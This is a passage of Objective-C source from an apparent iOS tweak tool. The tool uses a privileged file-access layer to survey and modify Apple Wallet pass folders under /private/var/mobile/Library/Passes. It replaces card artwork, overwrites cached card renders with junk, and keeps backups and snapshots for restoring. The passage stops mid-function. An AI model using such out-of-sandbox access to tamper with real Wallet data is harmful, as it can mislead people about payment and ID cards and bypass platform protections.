    if (![obj isKindOfClass:NSDictionary.class]) return @{ @"error": @"not a JSON object" };
    NSDictionary *m = (NSDictionary *)obj;
    NSMutableArray *artKeys = [NSMutableArray array];
    for (NSString *k in m.allKeys) {
        NSString *lower = k.lowercaseString;
        if ([lower containsString:@"cardbackground"] || [lower containsString:@"background"] ||
            [lower containsString:@"diffuse"] || [lower containsString:@"strip"]) {
            [artKeys addObject:k];
        }
    }
    return @{
        @"count": @(m.count),
        @"artKeys": artKeys,
        @"hasCombined2x": @(m[@"cardBackgroundCombined@2x.png"] != nil),
        @"hasCombined3x": @(m[@"cardBackgroundCombined@3x.png"] != nil),
        @"hasCombinedPDF": @(m[@"cardBackgroundCombined.pdf"] != nil),
    };
}

NSDictionary *hd_wallet_recon(void) {
    NSMutableArray *log = [NSMutableArray array];
    NSMutableDictionary *out = [NSMutableDictionary dictionary];

    if (!gProxy) {
        NSDictionary *c = hd_connect();
        [log addObject:[NSString stringWithFormat:@"connect -> ok=%@ control=%@",
                        c[@"ok"], c[@"control"] ?: c[@"error"] ?: @""]];
        if (![c[@"ok"] boolValue]) {
            out[@"ok"] = @NO;
            out[@"log"] = log;
            return out;
        }
    }

    NSString *passes = @"/private/var/mobile/Library/Passes";
    NSDictionary *pg = ReconGrant(passes, log);
    out[@"passesGrant"] = pg;
    out[@"ok"] = @([pg[@"ok"] boolValue]);
    if (![pg[@"ok"] boolValue]) {
        out[@"log"] = log;
        return out;
    }

    out[@"passesChildren"] = ReconChildNames(passes, 200);
    NSString *cards = [passes stringByAppendingPathComponent:@"Cards"];
    NSDictionary *cg = ReconGrant(cards, log);
    out[@"cardsGrant"] = cg;
    if (![cg[@"ok"] boolValue]) {
        out[@"log"] = log;
        return out;
    }

    NSDictionary *listing = hd_list(cards);
    NSArray *entries = listing[@"entries"] ?: @[];
    NSMutableArray *cardsOut = [NSMutableArray array];
    for (NSDictionary *e in entries) {
        if (cardsOut.count >= 60) break;
        NSString *name = e[@"name"] ?: @"?";
        NSString *path = e[@"path"] ?: [cards stringByAppendingPathComponent:name];
        BOOL isDir = [e[@"isDir"] boolValue];
        NSMutableDictionary *card = [NSMutableDictionary dictionary];
        card[@"name"] = name;
        card[@"isDir"] = @(isDir);
        card[@"size"] = e[@"size"] ?: @0;
        if (isDir) {
            card[@"children"] = ReconChildNames(path, 300);
            if ([name hasSuffix:@".pkpass"]) {
                card[@"metadata"] = ReconPassMetadata(path);
                card[@"manifest"] = ReconManifestSummary(path);
            }
        }
        [cardsOut addObject:card];
    }
    out[@"cards"] = cardsOut;
    out[@"log"] = log;
    return out;
}

#pragma mark - Wallet card art flash / restore

static NSString *WalletCardsRoot(void) {
    return @"/private/var/mobile/Library/Passes/Cards";
}

static NSString *SafeToken(NSString *s) {
    NSMutableString *m = [s mutableCopy];
    for (NSString *c in @[ @"/", @"+", @"=" ])
        [m replaceOccurrencesOfString:c withString:@"_" options:0 range:NSMakeRange(0, m.length)];
    return m;
}

static NSString *WalletBackupRoot(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    return [docs stringByAppendingPathComponent:@"WalletBackup"];
}

static NSDictionary *ReadWholeFile(NSString *path, NSUInteger maxTotal) {
    NSDictionary *st = hd_status(path);
    if (![st[@"exists"] boolValue])
        return @{ @"ok": @NO, @"errnoValue": st[@"errnoValue"] ?: @(ENOENT), @"data": [NSData data] };
    unsigned long long size = [st[@"size"] unsignedLongLongValue];
    NSMutableData *all = [NSMutableData data];
    const NSUInteger chunk = 4 * 1024 * 1024;
    for (unsigned long long off = 0; off < size && all.length < maxTotal; off += chunk) {
        unsigned long long remain = size - off;
        NSUInteger want = (NSUInteger)(remain < chunk ? remain : chunk);
        NSDictionary *rd = hd_read(path, off, want);
        if (![rd[@"ok"] boolValue])
            return @{ @"ok": @NO, @"errnoValue": rd[@"errnoValue"] ?: @0, @"data": all };
        NSData *d = rd[@"data"];
        if (!d.length) break;
        [all appendData:d];
        if (d.length < want) break;
    }
    return @{ @"ok": @YES, @"errnoValue": @0, @"data": all, @"size": @(all.length) };
}

static NSDictionary *RenamePath(NSString *from, NSString *to) {
    if (rename(from.fileSystemRepresentation, to.fileSystemRepresentation) == 0)
        return @{ @"ok": @YES, @"errnoValue": @0 };
    return @{ @"ok": @NO, @"errnoValue": @(errno) };
}

/// Restore the original art files from WalletBackup after a partial/failed write.
static BOOL RestoreArtFromBackup(NSString *pkpass, NSString *backupDir,
                                 NSArray<NSString *> *names, NSMutableArray *errors) {
    BOOL ok = YES;
    for (NSString *n in names) {
        NSString *src = [backupDir stringByAppendingPathComponent:n];
        NSData *data = [NSData dataWithContentsOfFile:src];
        if (!data.length) {
            [errors addObject:[NSString stringWithFormat:@"rollback missing backup %@", n]];
            ok = NO;
            continue;
        }
        NSString *dst = [pkpass stringByAppendingPathComponent:n];
        NSString *tmp = [pkpass stringByAppendingPathComponent:[n stringByAppendingString:@".hotd0g.rb"]];
        NSDictionary *w = hd_write_file(tmp, data);
        if ([w[@"ok"] boolValue] && [RenamePath(tmp, dst)[@"ok"] boolValue]) continue;
        hd_remove(tmp);
        if (![hd_write_file(dst, data)[@"ok"] boolValue]) {
            [errors addObject:[NSString stringWithFormat:@"rollback write %@ failed", n]];
            ok = NO;
        }
    }
    return ok;
}

static BOOL IsRegularArtFile(NSString *dir, NSString *name) {
    if (!( [name hasPrefix:@"cardBackgroundCombined"] ||
           [name hasPrefix:@"background"] ||
           [name hasPrefix:@"diffuse"] ||
           [name hasPrefix:@"strip"] )) return NO;
    NSDictionary *attrs = [[NSFileManager defaultManager]
                           attributesOfItemAtPath:[dir stringByAppendingPathComponent:name] error:NULL];
    return [attrs[NSFileType] isEqualToString:NSFileTypeRegular];
}

static NSArray<NSString *> *WalletArtFileNames(NSString *dir) {
    NSArray *files = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:NULL] ?: @[];
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    for (NSString *n in files) {
        if (IsRegularArtFile(dir, n)) [names addObject:n];
    }
    [names sortUsingSelector:@selector(localizedStandardCompare:)];
    return names;
}

/// Keep only the newest `keep` timestamped snapshot directories.
static void PruneSnapshots(NSString *backupDir, NSUInteger keep) {
    NSString *snapRoot = [backupDir stringByAppendingPathComponent:@"snapshots"];
    NSArray *entries = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:snapRoot error:NULL] ?: @[];
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    for (NSString *n in entries) {
        BOOL isDir = NO;
        NSString *path = [snapRoot stringByAppendingPathComponent:n];
        if ([[NSFileManager defaultManager] fileExistsAtPath:path isDirectory:&isDir] && isDir) {
            [names addObject:n];
        }
    }
    [names sortUsingSelector:@selector(compare:)];
    if (names.count <= keep) return;
    NSUInteger removeCount = names.count - keep;
    for (NSUInteger i = 0; i < removeCount; i++) {
        [[NSFileManager defaultManager] removeItemAtPath:
         [snapRoot stringByAppendingPathComponent:names[i]] error:NULL];
    }
}

/// Snapshot the current art into backupDir/snapshots/<timestamp>.
/// Returns the snapshot directory, or nil if any file could not be copied.
static NSString *CreateArtSnapshot(NSString *pkpass, NSString *backupDir,
                                   NSArray<NSString *> *names,
                                   NSMutableArray *errors) {
    if (!names.count) return nil;

    NSDateFormatter *fmt = [[NSDateFormatter alloc] init];
    fmt.locale = [NSLocale localeWithLocaleIdentifier:@"en_US_POSIX"];
    fmt.dateFormat = @"yyyyMMdd-HHmmss";
    NSString *stamp = [fmt stringFromDate:[NSDate date]];
    NSString *snapRoot = [backupDir stringByAppendingPathComponent:@"snapshots"];
    [[NSFileManager defaultManager] createDirectoryAtPath:snapRoot
                              withIntermediateDirectories:YES attributes:nil error:NULL];

    NSString *candidate = [snapRoot stringByAppendingPathComponent:stamp];
    int suffix = 1;
    while ([[NSFileManager defaultManager] fileExistsAtPath:candidate]) {
        candidate = [snapRoot stringByAppendingPathComponent:
                     [NSString stringWithFormat:@"%@-%d", stamp, suffix++]];
    }
    [[NSFileManager defaultManager] createDirectoryAtPath:candidate
                              withIntermediateDirectories:YES attributes:nil error:NULL];

    NSMutableArray *snapErrors = [NSMutableArray array];
    for (NSString *n in names) {
        NSDictionary *rd = ReadWholeFile([pkpass stringByAppendingPathComponent:n], 32 * 1024 * 1024);
        NSString *dst = [candidate stringByAppendingPathComponent:n];
        if (![rd[@"ok"] boolValue] || ![rd[@"data"] length] ||
            ![rd[@"data"] writeToFile:dst atomically:YES]) {
            [snapErrors addObject:n];
        }
    }
    if (snapErrors.count) {
        [[NSFileManager defaultManager] removeItemAtPath:candidate error:NULL];
        [errors addObjectsFromArray:snapErrors];
        return nil;
    }
    return candidate;
}

NSDictionary *hd_wallet_write_probe(void) {
    NSMutableArray *log = [NSMutableArray array];
    NSDictionary *g = WalletGrant(WalletCardsRoot(), log);
    if (![g[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant", @"grant": g, @"log": log };
    NSString *probe = [WalletCardsRoot() stringByAppendingPathComponent:
                       [NSString stringWithFormat:@".hotd0g_write_probe_%@", [[NSUUID UUID] UUIDString]]];
    NSData *payload = [@"hotd0g-write-probe" dataUsingEncoding:NSUTF8StringEncoding];
    NSDictionary *w = hd_write_file(probe, payload);
    NSDictionary *r = w[@"ok"] ? hd_read(probe, 0, 4096) : @{ @"ok": @NO };
    NSDictionary *rm = hd_remove(probe);
    BOOL ok = [w[@"ok"] boolValue] && [r[@"ok"] boolValue] && [rm[@"ok"] boolValue];
    return @{ @"ok": @(ok), @"stage": @"done", @"grant": g,
              @"write": w, @"read": r, @"remove": rm, @"log": log };
}

NSDictionary *hd_wallet_flash_card(NSString *cardID, NSData *png2x, NSData *png3x, NSData *pdf) {
    NSMutableArray *log = [NSMutableArray array];
    NSMutableArray *errors = [NSMutableArray array];
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    if (!cardID.length || !png2x.length || !png3x.length || !pdf.length) {
        return @{ @"ok": @NO, @"stage": @"input", @"error": @"missing cardID or image payload" };
    }

    NSString *pkpass = [[WalletCardsRoot() stringByAppendingPathComponent:cardID]
                        stringByAppendingPathExtension:@"pkpass"];
    NSDictionary *pg = WalletGrant(pkpass, log);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-pkpass", @"grant": pg, @"log": log };
    if (![hd_status(pkpass)[@"isDir"] boolValue])
        return @{ @"ok": @NO, @"stage": @"not-a-directory", @"path": pkpass, @"log": log };

    NSArray<NSString *> *names = @[
        @"cardBackgroundCombined@2x.png", @"cardBackgroundCombined@3x.png", @"cardBackgroundCombined.pdf",
        @"background@2x.png", @"background@3x.png", @"background.pdf",
        @"diffuse@2x.png", @"diffuse@3x.png",
        @"strip@2x.png", @"strip@3x.png", @"strip.pdf",
    ];

    NSMutableDictionary *existing = [NSMutableDictionary dictionary];
    NSDictionary *listing = hd_list(pkpass);
    for (NSDictionary *e in listing[@"entries"] ?: @[]) {
        NSString *n = e[@"name"];
        if (n && [names containsObject:n] && ![e[@"isDir"] boolValue]) existing[n] = e;
    }
    if (!existing.count) {
        return @{ @"ok": @NO, @"stage": @"no-art-files", @"path": pkpass, @"log": log };
    }

    NSString *backupDir = [WalletBackupRoot() stringByAppendingPathComponent:SafeToken(cardID)];
    [[NSFileManager defaultManager] createDirectoryAtPath:backupDir
                              withIntermediateDirectories:YES attributes:nil error:NULL];

    // Keep the display name with the backup so the backup list still has a
    // readable label when the card is temporarily absent from Wallet.
    NSDictionary *passMeta = ReconPassMetadata(pkpass);
    NSDictionary *metaOut = @{
        @"cardID": cardID,
        @"name": passMeta[@"description"] ?: cardID,
        @"organization": passMeta[@"organizationName"] ?: @"",
        @"updatedAt": @([[NSDate date] timeIntervalSince1970]),
    };
    NSData *metaData = [NSJSONSerialization dataWithJSONObject:metaOut options:0 error:NULL];
    if (metaData.length) {
        [metaData writeToFile:[backupDir stringByAppendingPathComponent:@"cardface-meta.json"]
                   atomically:YES];
    }

    // 1. Preserve the first/original backup across repeated applies.
    //    Only fill in variants that were never backed up; never overwrite an existing
    //    backup with the already-modified current art.
    NSArray *backupExisting = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:backupDir error:NULL] ?: @[];
    NSSet *backupSet = [NSSet setWithArray:backupExisting];
    BOOL hadOriginal = NO;
    for (NSString *n in backupExisting) {
        if (IsRegularArtFile(backupDir, n)) { hadOriginal = YES; break; }
    }
    NSMutableDictionary *backedUp = [NSMutableDictionary dictionary];
    for (NSString *n in existing) {
        NSString *dst = [backupDir stringByAppendingPathComponent:n];
        if ([backupSet containsObject:n]) {
            NSDictionary *attrs = [[NSFileManager defaultManager] attributesOfItemAtPath:dst error:NULL];
            NSNumber *size = attrs[NSFileSize];
            if (size.unsignedLongLongValue > 0) {
                backedUp[n] = size;
                continue;
            }
        }
        NSString *src = [pkpass stringByAppendingPathComponent:n];
        NSDictionary *rd = ReadWholeFile(src, 32 * 1024 * 1024);
        if (![rd[@"ok"] boolValue]) {
            [errors addObject:[NSString stringWithFormat:@"backup read %@ errno=%@", n, rd[@"errnoValue"] ?: @"?"]];
            continue;
        }
        NSData *data = rd[@"data"];
        if (![data writeToFile:dst atomically:YES]) {
            [errors addObject:[NSString stringWithFormat:@"backup write %@", n]];
            continue;
        }
        backedUp[n] = @(data.length);
    }
    if (errors.count) {
        out[@"ok"] = @NO;
        out[@"stage"] = @"backup";
        out[@"errors"] = errors;
        out[@"backupDir"] = backupDir;
        out[@"log"] = log;
        return out;
    }

    // 1b. Before a subsequent apply, snapshot the current (already-modified) art.
    //     The flat backup directory always keeps the first/original art.
    NSString *snapshotDir = nil;
    if (hadOriginal) {
        NSMutableArray *snapErrors = [NSMutableArray array];
        snapshotDir = CreateArtSnapshot(pkpass, backupDir, existing.allKeys, snapErrors);
        if (!snapshotDir) {
            [errors addObjectsFromArray:snapErrors];
            out[@"ok"] = @NO;
            out[@"stage"] = @"snapshot";
            out[@"errors"] = errors;
            out[@"backupDir"] = backupDir;
            out[@"log"] = log;
            return out;
        }
        PruneSnapshots(backupDir, 3);
    }

    // 2. Atomically replace each existing art variant with the test payload.
    NSMutableDictionary *payloads = [NSMutableDictionary dictionary];
    if (png2x.length) {
        payloads[@"cardBackgroundCombined@2x.png"] = png2x;
        payloads[@"background@2x.png"] = png2x;
        payloads[@"diffuse@2x.png"] = png2x;
        payloads[@"strip@2x.png"] = png2x;
    }
    if (png3x.length) {
        payloads[@"cardBackgroundCombined@3x.png"] = png3x;
        payloads[@"background@3x.png"] = png3x;
        payloads[@"diffuse@3x.png"] = png3x;
        payloads[@"strip@3x.png"] = png3x;
    }
    if (pdf.length) {
        payloads[@"cardBackgroundCombined.pdf"] = pdf;
        payloads[@"background.pdf"] = pdf;
        payloads[@"strip.pdf"] = pdf;
    }

    NSMutableDictionary *written = [NSMutableDictionary dictionary];
    for (NSString *n in payloads) {
        if (!existing[n]) continue; // only touch variants this card actually has
        NSString *dst = [pkpass stringByAppendingPathComponent:n];
        NSString *tmp = [pkpass stringByAppendingPathComponent:[n stringByAppendingString:@".hotd0g.tmp"]];
        NSDictionary *w = hd_write_file(tmp, payloads[n]);
        if (![w[@"ok"] boolValue]) {
            // Some pass directories disallow creating siblings but the file itself is writable.
            NSDictionary *direct = hd_write_file(dst, payloads[n]);
            if ([direct[@"ok"] boolValue]) {
                NSData *directPayload = payloads[n];
                written[n] = @(directPayload.length);
                continue;
            }
            [errors addObject:[NSString stringWithFormat:@"write %@ tmp=%@ direct=%@", n,
                               w[@"errnoValue"] ?: @"?", direct[@"errnoValue"] ?: @"?"]];
            continue;
        }
        NSDictionary *mv = RenamePath(tmp, dst);
        if (![mv[@"ok"] boolValue]) {
            [errors addObject:[NSString stringWithFormat:@"rename %@ errno=%@", n, mv[@"errnoValue"] ?: @"?"]];
            hd_remove(tmp);
            continue;
        }
        NSData *payload = payloads[n];
        written[n] = @(payload.length);
    }

    // 2b. Verify every written file; on any failure restore the whole original set.
    NSMutableArray<NSString *> *bad = [NSMutableArray array];
    for (NSString *n in written) {
        NSDictionary *st = hd_status([pkpass stringByAppendingPathComponent:n]);
        unsigned long long expected = [written[n] unsignedLongLongValue];
        unsigned long long actual = [st[@"size"] unsignedLongLongValue];
        if (![st[@"exists"] boolValue] || actual != expected) {
            [errors addObject:[NSString stringWithFormat:@"verify %@ size %llu != %llu",
                               n, actual, expected]];
            [bad addObject:n];
        }
    }
    BOOL rolledBack = NO;
    if (errors.count) {
        rolledBack = RestoreArtFromBackup(pkpass, backupDir, existing.allKeys, errors);
    }

    // 3. Invalidate the rendered front-face/thumbnail cache (best effort).
    NSMutableDictionary *cacheResult = [NSMutableDictionary dictionary];
    NSArray<NSString *> *cachePaths = @[
        [[WalletCardsRoot() stringByAppendingPathComponent:cardID] stringByAppendingString:@".cache"],
        [[WalletCardsRoot() stringByAppendingPathComponent:cardID] stringByAppendingString:@".pkcache"],
    ];
    for (NSString *cachePath in cachePaths) {
        if (![hd_status(cachePath)[@"isDir"] boolValue]) continue;
        NSDictionary *cg = WalletGrant(cachePath, log);
        if (![cg[@"ok"] boolValue]) { cacheResult[cachePath] = @{ @"grant": cg }; continue; }
        NSMutableDictionary *leaves = [NSMutableDictionary dictionary];
        for (NSString *leaf in @[ @"FrontFace", @"Preview", @"PlaceHolder" ]) {
            NSString *p = [cachePath stringByAppendingPathComponent:leaf];
            if (![hd_status(p)[@"exists"] boolValue]) continue;
            NSDictionary *w = hd_write_file(p, [@"corrupted" dataUsingEncoding:NSUTF8StringEncoding]);
            if (![w[@"ok"] boolValue]) {
                NSDictionary *rm = hd_remove(p);
                leaves[leaf] = @{ @"write": w, @"remove": rm };
            } else {
                leaves[leaf] = w;
            }
        }
        cacheResult[cachePath] = leaves;
    }

    out[@"ok"] = @(errors.count == 0 && written.count > 0);
    out[@"stage"] = errors.count == 0 ? @"done" : (rolledBack ? @"rolled-back" : @"rollback-failed");
    out[@"verified"] = @(bad.count == 0);
    out[@"rolledBack"] = @(rolledBack);
    out[@"cardID"] = cardID;
    out[@"pkpassPath"] = pkpass;
    out[@"backupDir"] = backupDir;
    out[@"snapshotDir"] = snapshotDir ?: @"";
    out[@"snapshot"] = snapshotDir ? snapshotDir.lastPathComponent : @"";
    out[@"backedUp"] = backedUp;
    out[@"written"] = written;
    out[@"errors"] = errors;
    out[@"cache"] = cacheResult;
    out[@"log"] = log;
    return out;
}

NSDictionary *hd_wallet_restore_card(NSString *cardID) {
    NSMutableArray *log = [NSMutableArray array];
    NSMutableArray *errors = [NSMutableArray array];
    if (!cardID.length) return @{ @"ok": @NO, @"stage": @"input", @"error": @"missing cardID" };

    NSString *pkpass = [[WalletCardsRoot() stringByAppendingPathComponent:cardID]
                        stringByAppendingPathExtension:@"pkpass"];
    NSDictionary *pg = WalletGrant(pkpass, log);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-pkpass", @"grant": pg, @"log": log };

    NSString *backupDir = [WalletBackupRoot() stringByAppendingPathComponent:SafeToken(cardID)];
    NSArray *files = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:backupDir error:NULL];
    if (!files.count)
        return @{ @"ok": @NO, @"stage": @"no-backup", @"backupDir": backupDir, @"log": log };

    // Preserve the current art before overwriting it with the original backup.
    NSArray<NSString *> *currentNames = WalletArtFileNames(pkpass);
    NSMutableArray *snapshotErrors = [NSMutableArray array];
    NSString *preRestoreSnapshot = CreateArtSnapshot(pkpass, backupDir, currentNames, snapshotErrors);
    if (currentNames.count && !preRestoreSnapshot) {
        [errors addObjectsFromArray:snapshotErrors];
        return @{ @"ok": @NO, @"stage": @"snapshot", @"errors": errors,
                  @"backupDir": backupDir, @"log": log };
    }

    NSMutableDictionary *restored = [NSMutableDictionary dictionary];
    for (NSString *n in files) {
        if (!IsRegularArtFile(backupDir, n)) continue;
        NSData *data = [NSData dataWithContentsOfFile:[backupDir stringByAppendingPathComponent:n]];
        if (!data.length) {
            [errors addObject:[NSString stringWithFormat:@"read backup %@", n]];
            continue;
        }
        NSString *dst = [pkpass stringByAppendingPathComponent:n];
        NSString *tmp = [pkpass stringByAppendingPathComponent:[n stringByAppendingString:@".hotd0g.tmp"]];
        NSDictionary *w = hd_write_file(tmp, data);
        if (![w[@"ok"] boolValue]) {
            NSDictionary *direct = hd_write_file(dst, data);
            if ([direct[@"ok"] boolValue]) {
                restored[n] = @(data.length);
                continue;
            }
            [errors addObject:[NSString stringWithFormat:@"restore write %@ tmp=%@ direct=%@", n,
                               w[@"errnoValue"] ?: @"?", direct[@"errnoValue"] ?: @"?"]];
            continue;
        }
        NSDictionary *mv = RenamePath(tmp, dst);
        if (![mv[@"ok"] boolValue]) {
            [errors addObject:[NSString stringWithFormat:@"restore rename %@ errno=%@", n, mv[@"errnoValue"] ?: @"?"]];
            hd_remove(tmp);
            continue;
        }
        restored[n] = @(data.length);
    }
    if (!restored.count) {
        return @{ @"ok": @NO, @"stage": @"no-backup", @"backupDir": backupDir, @"log": log };
    }

    for (NSString *n in restored) {
        NSDictionary *st = hd_status([pkpass stringByAppendingPathComponent:n]);
        unsigned long long expected = [restored[n] unsignedLongLongValue];
        unsigned long long actual = [st[@"size"] unsignedLongLongValue];
        if (![st[@"exists"] boolValue] || actual != expected) {
            [errors addObject:[NSString stringWithFormat:@"restore verify %@ size %llu != %llu",
                               n, actual, expected]];
        }
    }

    BOOL rolledBack = NO;
    if (errors.count && preRestoreSnapshot) {
        NSMutableArray *rollbackErrors = [NSMutableArray array];
        rolledBack = RestoreArtFromBackup(pkpass, preRestoreSnapshot, currentNames, rollbackErrors);
        [errors addObjectsFromArray:rollbackErrors];
    }
    if (errors.count == 0) {
        PruneSnapshots(backupDir, 3);
    }

    // Invalidate caches again so the restored art is rendered.
    NSArray<NSString *> *cachePaths = @[
        [[WalletCardsRoot() stringByAppendingPathComponent:cardID] stringByAppendingString:@".cache"],
        [[WalletCardsRoot() stringByAppendingPathComponent:cardID] stringByAppendingString:@".pkcache"],
    ];
    for (NSString *cachePath in cachePaths) {
        if (![hd_status(cachePath)[@"isDir"] boolValue]) continue;
        if (![WalletGrant(cachePath, log)[@"ok"] boolValue]) continue;
        for (NSString *leaf in @[ @"FrontFace", @"Preview", @"PlaceHolder" ]) {
            NSString *p = [cachePath stringByAppendingPathComponent:leaf];
            if ([hd_status(p)[@"exists"] boolValue])
                hd_write_file(p, [@"corrupted" dataUsingEncoding:NSUTF8StringEncoding]);
        }
    }

    return @{ @"ok": @(errors.count == 0), @"stage": @"done", @"cardID": cardID,
              @"snapshot": preRestoreSnapshot ? preRestoreSnapshot.lastPathComponent : @"",
              @"snapshotDir": preRestoreSnapshot ?: @"",
              @"previousSnapshot": preRestoreSnapshot ? preRestoreSnapshot.lastPathComponent : @"",
              @"rolledBack": @(rolledBack),
              @"backupDir": backupDir, @"restored": restored, @"errors": errors, @"log": log };
}

NSDictionary *hd_wallet_restore_snapshot(NSString *cardID, NSString *snapshot) {
    NSMutableArray *log = [NSMutableArray array];
    NSMutableArray *errors = [NSMutableArray array];
    if (!cardID.length || !snapshot.length)
        return @{ @"ok": @NO, @"stage": @"input", @"error": @"missing cardID or snapshot" };
    if ([snapshot containsString:@"/"] || [snapshot containsString:@".."])
        return @{ @"ok": @NO, @"stage": @"input", @"error": @"invalid snapshot name" };

    NSString *pkpass = [[WalletCardsRoot() stringByAppendingPathComponent:cardID]
                        stringByAppendingPathExtension:@"pkpass"];
    NSDictionary *pg = WalletGrant(pkpass, log);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-pkpass", @"grant": pg, @"log": log };

    NSString *snapRoot = [[WalletBackupRoot() stringByAppendingPathComponent:SafeToken(cardID)]
                          stringByAppendingPathComponent:@"snapshots"];
    NSString *sourceDir = [snapRoot stringByAppendingPathComponent:snapshot];
    if (![hd_status(sourceDir)[@"isDir"] boolValue])
        return @{ @"ok": @NO, @"stage": @"no-snapshot", @"sourceDir": sourceDir, @"log": log };

    // Preserve the current art before replacing it with the selected snapshot.
    NSString *backupDir = [WalletBackupRoot() stringByAppendingPathComponent:SafeToken(cardID)];
    NSArray<NSString *> *currentNames = WalletArtFileNames(pkpass);
    NSMutableArray *snapshotErrors = [NSMutableArray array];
    NSString *preRestoreSnapshot = CreateArtSnapshot(pkpass, backupDir, currentNames, snapshotErrors);
    if (currentNames.count && !preRestoreSnapshot) {
        [errors addObjectsFromArray:snapshotErrors];
        return @{ @"ok": @NO, @"stage": @"snapshot", @"errors": errors, @"log": log };
    }

    NSArray *files = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:sourceDir error:NULL] ?: @[];
    NSMutableDictionary *restored = [NSMutableDictionary dictionary];
    for (NSString *n in files) {
        if (!IsRegularArtFile(sourceDir, n)) continue;
        NSData *data = [NSData dataWithContentsOfFile:[sourceDir stringByAppendingPathComponent:n]];
        if (!data.length) {
            [errors addObject:[NSString stringWithFormat:@"read snapshot %@", n]];
            continue;
        }
        NSString *dst = [pkpass stringByAppendingPathComponent:n];
        NSString *tmp = [pkpass stringByAppendingPathComponent:[n stringByAppendingString:@".hotd0g.tmp"]];
        NSDictionary *w = hd_write_file(tmp, data);
        if (![w[@"ok"] boolValue]) {
            NSDictionary *direct = hd_write_file(dst, data);
            if ([direct[@"ok"] boolValue]) {
                restored[n] = @(data.length);
                continue;
            }
            [errors addObject:[NSString stringWithFormat:@"restore snapshot write %@ tmp=%@ direct=%@",
                               n, w[@"errnoValue"] ?: @"?", direct[@"errnoValue"] ?: @"?"]];
            continue;
        }
        NSDictionary *mv = RenamePath(tmp, dst);
        if (![mv[@"ok"] boolValue]) {
            [errors addObject:[NSString stringWithFormat:@"restore snapshot rename %@ errno=%@",
                               n, mv[@"errnoValue"] ?: @"?"]];
            hd_remove(tmp);
            continue;
        }
        restored[n] = @(data.length);
    }
    if (!restored.count)
        return @{ @"ok": @NO, @"stage": @"no-snapshot-files", @"sourceDir": sourceDir, @"log": log };

    for (NSString *n in restored) {
        NSDictionary *st = hd_status([pkpass stringByAppendingPathComponent:n]);
        unsigned long long expected = [restored[n] unsignedLongLongValue];
        unsigned long long actual = [st[@"size"] unsignedLongLongValue];
        if (![st[@"exists"] boolValue] || actual != expected) {
            [errors addObject:[NSString stringWithFormat:@"restore snapshot verify %@ size %llu != %llu",
                               n, actual, expected]];
        }
    }

    BOOL rolledBack = NO;
    if (errors.count && preRestoreSnapshot) {
        NSMutableArray *rollbackErrors = [NSMutableArray array];
        rolledBack = RestoreArtFromBackup(pkpass, preRestoreSnapshot, currentNames, rollbackErrors);
        [errors addObjectsFromArray:rollbackErrors];
    }
    if (errors.count == 0) {
        PruneSnapshots(backupDir, 3);
    }

    NSArray<NSString *> *cachePaths = @[
        [[WalletCardsRoot() stringByAppendingPathComponent:cardID] stringByAppendingString:@".cache"],
        [[WalletCardsRoot() stringByAppendingPathComponent:cardID] stringByAppendingString:@".pkcache"],
    ];
    for (NSString *cachePath in cachePaths) {
        if (![hd_status(cachePath)[@"isDir"] boolValue]) continue;
        if (![WalletGrant(cachePath, log)[@"ok"] boolValue]) continue;
        for (NSString *leaf in @[ @"FrontFace", @"Preview", @"PlaceHolder" ]) {
            NSString *p = [cachePath stringByAppendingPathComponent:leaf];
            if ([hd_status(p)[@"exists"] boolValue])
                hd_write_file(p, [@"corrupted" dataUsingEncoding:NSUTF8StringEncoding]);
        }
    }

    return @{ @"ok": @(errors.count == 0), @"stage": @"done", @"cardID": cardID,
              @"snapshot": snapshot, @"sourceDir": sourceDir,
              @"previousSnapshot": preRestoreSnapshot ? preRestoreSnapshot.lastPathComponent : @"",
              @"previousSnapshotDir": preRestoreSnapshot ?: @"",
              @"rolledBack": @(rolledBack),
              @"restored": restored, @"errors": errors, @"log": log };
}

#pragma mark - App-facing Wallet list / preview / backup

/// Restore an arbitrary backup directory (or one of its snapshots) into a
/// currently-present card. Used when an old backup's card ID no longer matches
/// the current Wallet card ID; the user picks the target card explicitly.
NSDictionary *hd_wallet_restore_backup_to_card(NSString *backupSafeID, NSString *snapshot,
                                               NSString *targetCardID) {
    NSMutableArray *log = [NSMutableArray array];
    NSMutableArray *errors = [NSMutableArray array];
    if (!backupSafeID.length || !targetCardID.length)
        return @{ @"ok": @NO, @"stage": @"input", @"error": @"missing backupSafeID or targetCardID" };
    if ([backupSafeID containsString:@"/"] || [backupSafeID containsString:@".."] ||
        [targetCardID containsString:@"/"] || [targetCardID containsString:@".."])
        return @{ @"ok": @NO, @"stage": @"input", @"error": @"invalid identifier" };
    if (snapshot.length && ([snapshot containsString:@"/"] || [snapshot containsString:@".."]))
        return @{ @"ok": @NO, @"stage": @"input", @"error": @"invalid snapshot name" };

    NSString *backupRoot = [WalletBackupRoot() stringByAppendingPathComponent:backupSafeID];
    NSString *sourceDir = backupRoot;
    if (snapshot.length) {
        sourceDir = [[backupRoot stringByAppendingPathComponent:@"snapshots"]
                     stringByAppendingPathComponent:snapshot];
    }
    if (![hd_status(sourceDir)[@"isDir"] boolValue])
        return @{ @"ok": @NO, @"stage": @"no-backup", @"sourceDir": sourceDir, @"log": log };

    NSString *pkpass = [[WalletCardsRoot() stringByAppendingPathComponent:targetCardID]
                        stringByAppendingPathExtension:@"pkpass"];
    NSDictionary *pg = WalletGrant(pkpass, log);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-pkpass", @"grant": pg, @"log": log };

    NSString *targetBackupDir = [WalletBackupRoot() stringByAppendingPathComponent:SafeToken(targetCardID)];
    [[NSFileManager defaultManager] createDirectoryAtPath:targetBackupDir
                              withIntermediateDirectories:YES attributes:nil error:NULL];

    NSArray<NSString *> *currentNames = WalletArtFileNames(pkpass);
